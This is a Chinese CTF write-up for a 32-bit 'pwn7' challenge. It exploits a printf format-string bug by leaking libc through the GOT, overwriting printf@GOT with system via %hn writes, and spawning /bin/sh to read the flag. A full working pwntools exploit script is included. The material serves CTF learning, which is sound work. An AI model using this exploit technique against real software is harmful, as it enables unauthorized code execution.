# pwn7 — 格式化字符串 → GOT 劫持

- 日期：2026-10-08
- 分类：pwn
- 来源/平台：`HOST:PORT`
- 标签：#pwn #格式化字符串 #GOT #printf #32位
- 状态：🟢已复现（**flag 已拿到**）

## 1. 一句话结论

`printf(buf)` 格式化字符串漏洞：`%6$s` 读 GOT 泄漏 libc，`%6$hn / %7$hn` 把 `printf@got` 改成 `system`，
下一轮 `printf(buf)` 就变成 `system(buf)`，发 `/bin/sh` 拿 shell。

## 2. 环境与保护

```
checksec:
  RELRO: Partial RELRO      ← GOT 可写，能劫持
  STACK CANARY: No canary   ← 源码里有 __readgsdword，但 main 是 __noreturn，校验被编译器删了
  NX: enabled
  PIE: No PIE               ← GOT 地址固定
  FORTIFY: No
架构: 32 位 (i386)
远程 libc: libc6-i386 2.23-0ubuntu11.2 (Ubuntu 16.04 i386)
```

## 3. 漏洞点

```c
int __cdecl __noreturn main(int argc, const char **argv, const char **envp)
{
  char buf[100];              // [ebp-0x70]
  unsigned int v4;            // [ebp-0x0C]  canary 槽（死代码）
  v4 = __readgsdword(0x14u);
  setbuf(stdin, 0); setbuf(stdout, 0); setbuf(stderr, 0);
  puts("Do you know repeater?");
  while ( 1 )
  {
    read(0, buf, 0x64u);      // 最多 100 字节
    printf(buf);              // ★ 格式化字符串漏洞
    putchar(10);
  }
}
```

- `printf(buf)` 把缓冲区当格式串 → 任意读 + 任意写；
- `while(1)` 让 printf 可以**反复触发**，这是"改 GOT 再下一轮生效"的前提（也是 Full RELRO 下能打返回地址的前提）；
- `read` 上限 `0x64` = 100 字节，**payload 不能超**。

### 偏移是怎么来的（实测）

```
%p%p%p%p%p%p...  →
   %1$ = 0xff8edc78   （read 残留，就是 &buf）
   %2$ = 0x64         （read 残留的参数 100）
   %3$ = 0xec8239db
   %4$ = 0xff8edc9e
   %5$ = 0xff8edd9c
   %6$ = 0x252e7025   ← 我们的输入 "%p."（字节 25 70 2e 25）
```

**`%6$` 就是缓冲区起始**（32 位参数全在栈上，从参数区底部往上数 6 格正好到 `buf`）。
通用测法：`AAAA%N$p` → 出现 `0x41414141` 即命中。

## 4. 利用步骤（真实数字）

```
① readelf -r ./pwn7
     setbuf@got = 0x0804a00c    read@got   = 0x0804a010
     printf@got = 0x0804a014    puts@got   = 0x0804a018
     putchar@got= 0x0804a020    __libc_start_main@got = 0x0804a01c

② 泄漏：p32(0x0804a014) + b"|%6$s|"
     读出 printf 运行时地址 = 0xf1a2f030
     libc base = 0xf1a2f030 - 0x49030 = 0xf19e6000
     system    = 0xf19e6000 + 0x3a950 = 0xf1a20950

③ 通过 libc.rip 识别远程 libc：libc6-i386_2.23-0ubuntu11.2
     关键偏移：printf 0x49030 / puts 0x5f150 / read 0xd4440 /
               setbuf 0x65460 / putchar 0x60db0 / system 0x3a950

④ 写入：把 system 拆成低/高 16 位，用 %hn 分两次写到 printf@got
     lo = 0x0950 = 2384      hi = 0xf1a2 = 61858
     payload = 14 a0 04 08 | 16 a0 04 08 | %2376c%6$hn | %59474c%7$hn

⑤ 触发：等这轮输出（约 61858 个填充字符）结束后发 b"/bin/sh\x00"
     → 下一轮 printf(buf) 实际执行 system("/bin/sh")

⑥ 读 flag：容器极简（连 id 都没有、/dev/null 不可写）
     用纯 shell 内建命令：while read l; do echo "$l"; done < /flag
```

## 5. 完整 exp

- `exp.py` —— pwntools 版（推荐，本地跑通并取得 flag）
- `exp_socket.py` —— 纯 socket 版，不依赖 pwntools
- `leak_got.py` —— 只做 GOT 泄漏的小工具

## 6. 踩过的坑

| 坑 | 现象 | 解决 |
|---|---|---|
| payload 超长 | `read` 只读 0x64 | 用 `%hn` 分两次写，别用一次 `%n` |
| `%s` 截断 | 地址里有 `\x00` 就提前结束 | 前后加 `\|` 定界；换 GOT 符号重试；用满 4 字节判断 |
| payload 被切开 | `read` 拿到数据就返回，分两次发会变成两个不完整格式串 | **一次 `send()` 发完** |
| 地址算错 | ASLR 每次连接 base 都不同（实测 0xf23c5000 / 0xf19e6000） | **泄漏和写入必须同一次连接** |
| 命令被吞 | `/bin/sh` 被同一个 `read` 吃掉 | 等这轮输出结束再发；`/bin/sh` **带 `\x00`** |
| 容器太简 | `id` 不存在；`2>/dev/null` 因 `/dev/null` 不可写导致整条命令不执行 | 用 shell 内建命令读文件 |
| 误以为有 canary | 反编译里有 `__readgsdword` | `checksec` 报 No canary，`__noreturn` 把校验删了 |

## 7. flag

```
flag{***}
```

## 8. 可复用片段

- 格式化字符串通用手法 → `03_技法\pwn\格式化字符串利用.md`
- GOT / PLT 基础 → `03_技法\pwn\GOT与PLT表.md`
- gdb 看延迟绑定 → `03_技法\pwn\gdb看GOT延迟绑定.md`
- exp 骨架 → `04_套路\exp模板\exp_格式化字符串.md`
- libc 识别工具 → `90_工具与配置\查libc版本_脚本.py`

## 完整 exp

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# pwn7 - 32bit format string -> overwrite printf@GOT with system
#
# vuln : read(0, buf, 0x64); printf(buf);        // buf 是第 6 个参数
# target: remote HOST:PORT
# remote libc: libc6-i386 2.23-0ubuntu11.2 (Ubuntu 16.04 i386)
#
# leak  ->  identify libc  ->  write system into printf@got  ->  system("/bin/sh")
from pwn import *
import time

context(arch='i386', os='linux', log_level='info')

HOST, PORT = 'HOST:PORT', 18178

# ---- 来自 readelf -r ./pwn7 (No PIE，本地/远程一致) ----
PRINTF_GOT = 0x0804a014
PUTS_GOT   = 0x0804a018

# ---- 来自 libc.rip 识别出的 libc6-i386_2.23-0ubuntu11.2 ----
PRINTF_OFF = 0x49030
PUTS_OFF   = 0x5f150
SYSTEM_OFF = 0x3a950

OFF = 6                                  # buf 在 printf 参数表中的下标


def leak(p, got):
    """用 %s 读 GOT 表项，前后加 '|' 做定界，避开 \\x00 截断带来的解析问题"""
    p.send(p32(got) + b'|%6$s|')
    out = p.recv(timeout=1.5)
    if len(out) < 7 or out[4:5] != b'|':
        return None
    body = out[5:-2]
    return u32(body[:4]) if len(body) >= 4 else None


def main():
    p = remote(HOST, PORT)
    p.recvuntil(b'Do you know repeater?\n')

    # ---- 1) 泄漏 libc 基址（同一次连接内完成） ----
    printf_addr = leak(p, PRINTF_GOT)
    if printf_addr is None:
        puts_addr = leak(p, PUTS_GOT)
        base = puts_addr - PUTS_OFF
    else:
        base = printf_addr - PRINTF_OFF
    system = base + SYSTEM_OFF
    log.success('printf = %#x   libc base = %#x   system = %#x'
                % (printf_addr, base, system))

    # ---- 2) %hn 分两段把 printf@got 写成 system ----
    lo, hi = system & 0xffff, (system >> 16) & 0xffff
    pairs = sorted([(PRINTF_GOT, lo), (PRINTF_GOT + 2, hi)], key=lambda x: x[1])

    payload = b''.join(p32(a) for a, _ in pairs)
    printed = 4 * len(pairs)             # 开头这几字节地址本身也会被打印
    for i, (_, v) in enumerate(pairs):
        pad = (v - printed) & 0xffff
        if pad:
            payload += b'%' + str(pad).encode() + b'c'
        payload += b'%' + str(OFF + i).encode() + b'$hn'
        printed = (printed + pad) & 0xffff

    assert len(payload) <= 100, 'payload too long: %d' % len(payload)
    log.info('payload (%d bytes) = %r' % (len(payload), payload))

    p.send(payload)                      # 必须一次发完，read 只读 0x64
    p.recvuntil(b'\n')                   # 等这一轮 printf 把填充吐完
    time.sleep(0.3)

    # ---- 3) 下一轮 printf(buf) 已经变成 system(buf) ----
    p.send(b'/bin/sh\x00')               # 带 \x00，避免读到 buf 里的残留
    time.sleep(0.5)
    p.sendline(b'echo FLAG_START; while read l; do echo "$l"; done < /flag; echo FLAG_END')
    p.interactive()


if __name__ == '__main__':
    main()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```
